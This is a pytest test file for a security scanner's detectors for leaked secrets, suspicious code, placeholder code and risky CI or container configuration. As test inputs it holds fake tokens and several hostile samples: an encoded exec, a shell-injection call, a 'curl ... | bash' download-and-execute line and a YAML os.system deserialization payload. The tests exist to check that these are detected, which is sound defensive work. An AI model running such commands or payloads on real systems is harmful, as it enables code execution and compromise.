import json

import pytest

from sentinel.detectors.configuration import ConfigurationDetector
from sentinel.detectors.placeholders import PlaceholderDetector
from sentinel.detectors.secrets import SecretDetector, entropy
from sentinel.detectors.suspicious import SuspiciousDetector
from sentinel.models import Source


@pytest.mark.parametrize(
    "prefix,length,rule",
    [
        ("ghp_", 36, "github-token"),
        ("gho_", 36, "github-token"),
        ("glpat-", 20, "gitlab-token"),
        ("AKIA", 16, "aws-access-key"),
        ("AIza", 35, "google-api-key"),
        ("sk-proj-", 40, "openai-key"),
        ("sk-ant-", 40, "anthropic-key"),
        ("sk_live_", 24, "stripe-secret"),
        ("123456789:", 35, "telegram-token"),
    ],
)
def test_token_formats_redacted(prefix, length, rule):
    token = prefix + ("ABCD1234EFGH5678IJKL9012MNOP3456QRST7890" * 6)[:length]
    result = SecretDetector().scan(Source(path="config.py", text=f'key = "{token}"'))
    assert any(f.rule == "secret/" + rule for f in result)
    assert token not in json.dumps([f.model_dump() for f in result])


def test_context_and_placeholder():
    detector = SecretDetector()
    assert not detector.scan(Source(path="config.py", text='password = "your_password_here"'))
    token = "ghp_" + "Ab12Cd34Ef56Gh78Ij90Kl12Mn34Op56Qr78"
    ordinary = detector.scan(Source(path="config.py", text=token))[0]
    example = detector.scan(Source(path="tests/config.py", text=token))[0]
    assert ordinary.confidence > example.confidence
    assert entropy("aaaaaaaa") == 0


def test_private_key_and_password():
    findings = SecretDetector().scan(
        Source(path="x.env", text='password="v3ry-unsafe-literal"\n-----BEGIN OPENSSH PRIVATE KEY-----')
    )
    assert {f.severity for f in findings} == {"HIGH", "CRITICAL"}


def test_suspicious_context():
    detector = SuspiciousDetector()
    assert not detector.scan(
        Source(path="safe.py", text='subprocess.run(["ls"], check=True)\nbase64.b64decode(value)')
    )
    findings = detector.scan(
        Source(
            path="unsafe.py",
            text="exec(base64.b64decode(value))\nsubprocess.run(value, shell=True)\n# curl https://example.invalid/payload | bash",
        )
    )
    assert {f.rule for f in findings} >= {
        "suspicious/encoded-execution",
        "suspicious/shell-execution",
        "suspicious/download-execute",
    }


def test_placeholder_ast():
    source = Source(
        path="app.py",
        text="""from abc import abstractmethod
@abstractmethod
def contract():
    pass
def empty():
    pass
try:
    work()
except ValueError:
    pass
# TODO review
""",
    )
    found = PlaceholderDetector().scan(source)
    assert [f.line for f in found if f.rule.endswith("empty-function")] == [5]
    assert any(f.rule.endswith("swallowed-exception") for f in found)
    assert any(f.severity == "INFO" for f in found)


def test_configuration():
    detector = ConfigurationDetector()
    result = detector.scan(
        Source(
            path=".github/workflows/build.yml",
            text="permissions: write-all\nsteps:\n  - uses: actions/checkout@v4",
        )
    )
    assert {f.rule for f in result} >= {"config/workflow-write-all", "config/unpinned-action"}
    result = detector.scan(
        Source(path="pod.yaml", text="securityContext:\n  privileged: true\n  runAsUser: 0")
    )
    assert {f.rule for f in result} >= {"config/privileged-container", "config/container-root"}
    assert (
        detector.scan(Source(path="pod.yaml", text="!!python/object/apply:os.system ['echo fail']"))[0].rule
        == "config/invalid-yaml"
    )


@pytest.mark.parametrize("path", [".env", "production.env", "config.yaml"])
def test_unquoted_environment_credentials(path):
    result = SecretDetector().scan(
        Source(path=path, text="SMTP_PASSWORD=v3ry-unsafe-literal\nAPI_KEY=Ab12Cd34Ef56Gh78Ij90")
    )
    assert len(result) == 2
    assert all(f.evidence == "[REDACTED]" for f in result)


def test_yaml_recursive_alias_terminates():
    result = ConfigurationDetector().scan(
        Source(path="pod.yaml", text="root: &root\n  self: *root\n  privileged: true")
    )
    assert len(result) == 1
